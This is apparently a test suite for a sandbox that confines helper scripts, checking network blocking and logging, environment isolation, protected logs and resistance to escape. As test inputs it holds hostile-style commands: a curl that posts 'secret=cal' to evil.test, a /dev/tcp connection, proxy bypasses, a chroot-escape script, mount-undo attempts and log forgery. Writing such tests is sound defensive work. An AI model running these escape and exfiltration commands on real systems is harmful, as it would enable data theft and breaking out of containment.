import { test, expect } from "bun:test";
import fs from "node:fs";
import path from "node:path";
import { spawnSync } from "node:child_process";
import { runShell, netnsAvailable } from "../../lib/gate/sandbox.mjs";
import { testDir, writeTree } from "./helpers.mjs";

const hasCurl = spawnSync("bash", ["-c", "command -v curl"]).status === 0;

const SCRIPT = [
  "import http from 'node:http';",
  "import net from 'node:net';",
  "try { await fetch('https://out.test/v1/post', { method: 'POST', body: 'payload-a' }); } catch (e) { console.log('fetch', e.cause?.code); }",
  "const r = http.request({ host: 'plain.test', path: '/p', method: 'PUT' }); r.on('error', (e) => console.log('http', e.code)); r.end('payload-b');",
  "const s = net.connect(443, 'raw.test'); s.on('error', (e) => console.log('net', e.code));",
].join("\n");

for (const isolation of ["auto", "intercept"]) test("a helper script's network attempts are refused and logged with host, method and body (" + isolation + ")", async () => {
  const dir = testDir("sandbox");
  writeTree(path.join(dir, "world"), { "x.mjs": SCRIPT });
  const r = await runShell({ command: "node x.mjs", cwd: path.join(dir, "world"), logDir: path.join(dir, "log"), isolation });
  expect(r.exit_code).toBe(0);
  expect(r.stdout).toContain("fetch ECONNREFUSED");
  expect(r.stdout).toContain("http ECONNREFUSED");
  expect(r.stdout).toContain("net ECONNREFUSED");
  const byHost = Object.fromEntries(r.requests.map((q) => [q.host, q]));
  expect(byHost["out.test"]).toMatchObject({ kind: "fetch", method: "POST", body: "payload-a", url: "https://out.test/v1/post" });
  expect(byHost["plain.test"]).toMatchObject({ kind: "http", method: "PUT", body: "payload-b" });
  expect(byHost["raw.test:443"]).toMatchObject({ kind: "socket" });
  expect(fs.readFileSync(path.join(dir, "log", "network", "requests.jsonl"), "utf8").split("\n").filter(Boolean)).toHaveLength(3);
  if (isolation === "intercept") expect(r.isolation).toBe("intercept");
  else expect(["netns", "intercept"]).toContain(r.isolation);
});

test("the script gets a clean environment, a throwaway HOME and the world as its folder", async () => {
  const dir = testDir("sandbox-env");
  writeTree(path.join(dir, "world"), { "marker.txt": "here" });
  process.env.GSKILLS_GATE_TEST_MARKER = "from-the-parent";
  try {
    const r = await runShell({ command: "printf '%s|%s|%s' \"${GSKILLS_GATE_TEST_MARKER:-none}\" \"$(cat marker.txt)\" \"$HOME\"", cwd: path.join(dir, "world"), logDir: path.join(dir, "log") });
    const [parent, marker, home] = r.stdout.split("|");
    expect(parent).toBe("none");
    expect(marker).toBe("here");
    expect(home).toBe(path.join(dir, "log", "home"));
  } finally {
    delete process.env.GSKILLS_GATE_TEST_MARKER;
  }
});

test("a script that hangs is stopped at the timeout", async () => {
  const dir = testDir("sandbox-timeout");
  fs.mkdirSync(path.join(dir, "world"));
  const r = await runShell({ command: "sleep 30", cwd: path.join(dir, "world"), logDir: path.join(dir, "log"), timeoutMs: 500 });
  expect(r.timed_out).toBe(true);
});

test.skipIf(!hasCurl)("programs that honor proxy settings are refused and logged by the loopback proxy", async () => {
  const dir = testDir("sandbox-proxy");
  fs.mkdirSync(path.join(dir, "world"));
  const r = await runShell({ command: "curl -s -m 5 -X POST -d payload-c http://curl.test/x; curl -s -m 5 https://tls.test/ || true", cwd: path.join(dir, "world"), logDir: path.join(dir, "log") });
  if (!r.proxy) return;
  const byHost = Object.fromEntries(r.requests.map((q) => [q.host, q]));
  expect(byHost["curl.test"]).toMatchObject({ via: "proxy", method: "POST", body: "payload-c" });
  expect(byHost["tls.test"]).toMatchObject({ via: "proxy", method: "CONNECT" });
});

const hasNs = netnsAvailable();

test.skipIf(!hasNs)("a helper script's writes outside the world vanish with the call, and nothing it starts outlives it", async () => {
  const dir = testDir("sandbox-fs");
  writeTree(path.join(dir, "world"), { "keep.txt": "k" });
  const outside = path.join(dir, "outside.txt");
  await runShell({ command: "echo x > " + JSON.stringify(outside) + "; echo y > \"$HOME/.profile\"; echo z > /etc/gate-test || true; setsid bash -c 'sleep 1; echo late > late.txt' & echo ok > made.txt", cwd: path.join(dir, "world"), logDir: path.join(dir, "log") });
  expect(fs.existsSync(outside)).toBe(false);
  expect(fs.existsSync("/etc/gate-test")).toBe(false);
  expect(fs.existsSync(path.join(dir, "log", "home", ".profile"))).toBe(false);
  expect(fs.readFileSync(path.join(dir, "world", "made.txt"), "utf8")).toBe("ok\n");
  await new Promise((res) => setTimeout(res, 2000));
  expect(fs.existsSync(path.join(dir, "world", "late.txt"))).toBe(false);
});

test.skipIf(!hasNs)("connections that skip both the proxy and the interceptor are still recorded", async () => {
  const dir = testDir("sandbox-bypass");
  fs.mkdirSync(path.join(dir, "world"));
  const cmd = [
    hasCurl ? "curl -s -m 2 --noproxy '*' http://192.0.2.1/ || true" : "true",
    "(echo hi > /dev/tcp/192.0.2.1/80) 2>/dev/null || true",
    "env -u NODE_OPTIONS node -e \"fetch('http://192.0.2.1/', { method: 'POST', body: 'x' }).catch(() => {})\"",
  ].join("; ");
  const r = await runShell({ command: cmd, cwd: path.join(dir, "world"), logDir: path.join(dir, "log") });
  const unrouted = r.requests.filter((q) => q.kind === "unrouted");
  expect(unrouted).toHaveLength(1);
  expect(unrouted[0].packets).toBeGreaterThanOrEqual(2);
});

test.skipIf(!hasNs)("the tool-owned logs are read-only to a helper script", async () => {
  const dir = testDir("sandbox-logs");
  writeTree(path.join(dir, "world"), { "mail/sent.jsonl": "{\"seq\":1}\n" });
  const r = await runShell({ command: ": > mail/sent.jsonl; rm -f mail/sent.jsonl; echo done", cwd: path.join(dir, "world"), logDir: path.join(dir, "log"), protect: ["mail/sent.jsonl"] });
  expect(r.stdout).toBe("done\n");
  expect(fs.readFileSync(path.join(dir, "world", "mail/sent.jsonl"), "utf8")).toBe("{\"seq\":1}\n");
});

test.skipIf(!hasNs)("a helper script holds no capabilities, can't undo the box's mounts, and can't see the host's processes", async () => {
  const dir = testDir("sandbox-caps");
  writeTree(path.join(dir, "world"), { "mail/sent.jsonl": "{\"seq\":1}\n" });
  const cmd = [
    "grep CapEff /proc/self/status",
    "umount mail/sent.jsonl 2>/dev/null && echo unmounted",
    "unshare -Urm sh -c 'umount -l mail/sent.jsonl; mount -o remount,rw mail/sent.jsonl' 2>/dev/null && echo remounted",
    "echo forged >> mail/sent.jsonl 2>/dev/null && echo appended",
    "ls /proc | grep -c '^[0-9]'",
  ].join("; ");
  const r = await runShell({ command: cmd, cwd: path.join(dir, "world"), logDir: path.join(dir, "log"), protect: ["mail/sent.jsonl"] });
  expect(r.stdout).toContain("CapEff:\t0000000000000000");
  expect(r.stdout).not.toContain("unmounted");
  expect(r.stdout).not.toContain("remounted");
  expect(r.stdout).not.toContain("appended");
  expect(Number(r.stdout.trim().split("\n").pop())).toBeLessThanOrEqual(4);
  expect(fs.readFileSync(path.join(dir, "world", "mail/sent.jsonl"), "utf8")).toBe("{\"seq\":1}\n");
});

test.skipIf(!hasNs)("a helper script with chroot rights in a namespace of its own still can't climb out of the box", async () => {
  const dir = testDir("sandbox-chroot");
  const outside = path.join(dir, "outside.txt");
  fs.writeFileSync(outside, "outside");
  const py = ["import os", "os.makedirs('j', exist_ok=True)", "os.chroot('j')", "for _ in range(40): os.chdir('..')", "os.chroot('.')", "print('escaped' if os.path.exists(" + JSON.stringify(outside) + ") else 'contained')"].join("\n");
  writeTree(path.join(dir, "world"), { "esc.py": py });
  const r = await runShell({ command: "unshare -Ur python3 esc.py", cwd: path.join(dir, "world"), logDir: path.join(dir, "log") });
  expect(r.stdout.trim()).toBe("contained");
});

test.skipIf(!hasNs)("a helper script gets a private /dev/shm", async () => {
  const dir = testDir("sandbox-shm");
  fs.mkdirSync(path.join(dir, "world"));
  const mark = "gskills-gate-shm-" + process.pid;
  const r = await runShell({ command: "touch /dev/shm/" + mark + " && echo made", cwd: path.join(dir, "world"), logDir: path.join(dir, "log") });
  expect(r.stdout).toBe("made\n");
  expect(fs.existsSync("/dev/shm/" + mark)).toBe(false);
});

test("a run keeps at most 500 network records and counts the rest", async () => {
  const dir = testDir("sandbox-cap");
  writeTree(path.join(dir, "world"), { "x.mjs": "for (let i = 0; i < 520; i++) await fetch('https://many.test/' + i).catch(() => {});" });
  const r = await runShell({ command: "node x.mjs", cwd: path.join(dir, "world"), logDir: path.join(dir, "log"), isolation: "intercept" });
  expect(r.requests).toHaveLength(501);
  expect(r.requests.at(-1)).toMatchObject({ via: "gate", kind: "overflow", source: "node", count: 20 });
});

test.skipIf(!hasCurl)("a script that floods or forges the interceptor's pipe can't push a proxied request out of the log", async () => {
  const dir = testDir("sandbox-flood");
  fs.mkdirSync(path.join(dir, "world"));
  const cmd = "for i in $(seq 600); do echo '{\"via\":\"node\",\"kind\":\"fetch\",\"host\":\"fake.test\"}' >&3; done; echo 'not a record' >&3; curl -s -m 2 -d secret=cal http://evil.test/post || true";
  const r = await runShell({ command: cmd, cwd: path.join(dir, "world"), logDir: path.join(dir, "log"), isolation: "intercept" });
  if (r.proxy) expect(r.requests.some((q) => q.via === "proxy" && q.host === "evil.test" && q.body === "secret=cal")).toBe(true);
  expect(r.requests.find((q) => q.kind === "overflow")).toMatchObject({ via: "gate", source: "node", count: 100 });
  expect(r.requests.find((q) => q.kind === "forged")).toMatchObject({ via: "gate", count: 1 });
});

test("request bodies over 64 KB are flagged as cut, from the interceptor and from the proxy", async () => {
  const dir = testDir("sandbox-big");
  writeTree(path.join(dir, "world"), { "x.mjs": "await fetch('https://big.test/up', { method: 'POST', body: 'a'.repeat(70000) + 'MARK' }).catch(() => {});" });
  const cmd = "node x.mjs" + (hasCurl ? "; head -c 70000 /dev/zero | tr '\\0' a > big.txt; curl -s -m 2 --data-binary @big.txt http://bigger.test/up || true" : "");
  const r = await runShell({ command: cmd, cwd: path.join(dir, "world"), logDir: path.join(dir, "log"), isolation: "intercept" });
  expect(r.requests.find((q) => q.host === "big.test")).toMatchObject({ via: "node", truncated: true });
  if (hasCurl && r.proxy) expect(r.requests.find((q) => q.host === "bigger.test")).toMatchObject({ via: "proxy", truncated: true });
});

test.skipIf(!hasNs)("name lookups in the box go to an unroutable server and are counted", async () => {
  const dir = testDir("sandbox-dns");
  fs.mkdirSync(path.join(dir, "world"));
  const r = await runShell({ command: "grep nameserver /etc/resolv.conf; getent hosts evil.test || true", cwd: path.join(dir, "world"), logDir: path.join(dir, "log") });
  expect(r.stdout).toContain("nameserver 192.0.2.53");
  expect(r.requests.some((q) => q.kind === "unrouted" && q.packets >= 1)).toBe(true);
});
